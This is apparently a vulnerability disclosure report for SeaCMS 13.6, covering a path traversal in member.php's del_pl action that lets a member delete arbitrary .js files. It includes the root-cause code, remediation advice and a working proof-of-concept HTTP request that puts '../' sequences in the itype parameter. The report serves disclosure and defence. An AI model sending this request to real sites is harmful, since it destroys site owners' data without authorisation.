# SeaCMS 13.6 Member `del_pl` Path Traversal File Deletion

## Submission Fields

- Vendor: SeaCMS
- Product: SeaCMS
- Affected version: 13.6, verified
- Component: `member.php?action=del_pl`
- Vulnerability class: Path Traversal / Arbitrary File Deletion
- CWE: CWE-22, CWE-73
- Suggested CVSS v3.1: 6.5, `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H`
- Authentication required: Low-privileged member
- User interaction: None
- Remote attack vector: Yes

## Description

SeaCMS 13.6 lets an authenticated member delete a comment and then delete a related comment-cache file. The `itype` and `vid` request parameters are concatenated into the cache path without path normalization or boundary checks. A member can traverse out of the intended cache directory and delete any `.js` file writable by the web server process.

## Root Cause

`seacms/member.php:1866` handles `action=del_pl`.

The cache file path is built from request-controlled values:

```php
delfile("data/cache/review/$itype/$vid.js");
```

`seacms/include/common.file.func.php:2239` deletes the path without canonicalization:

```php
function delFile($filename)
{
    if(file_exists($filename))
    {
        @unlink($filename);
    }
}
```

## Proof of Concept

As a normal authenticated member with a comment id owned by that member:

```http
GET /member.php?action=del_pl&id=<comment-id>&itype=../../../uploads&vid=c008_remote_marker HTTP/1.1
Host: <target>
Cookie: PHPSESSID=<member-session>
```

The target file is:

```text
uploads/c008_remote_marker.js
```

## Observed Result

In the authorized test environment, a marker file under `uploads/` owned by the web server was deleted. The related comment row was also removed, confirming the vulnerable branch executed.

## Expected Result

Deleting a comment should only delete the intended cache file under `data/cache/review/<numeric-type>/<numeric-video-id>.js`.

## Remediation

- Cast `itype` and `vid` to integers before path construction.
- Canonicalize the final path with `realpath()` and ensure it remains under `data/cache/review/`.
- Do not accept path fragments from request parameters.
- Avoid suppressing file operation errors during security-sensitive deletion.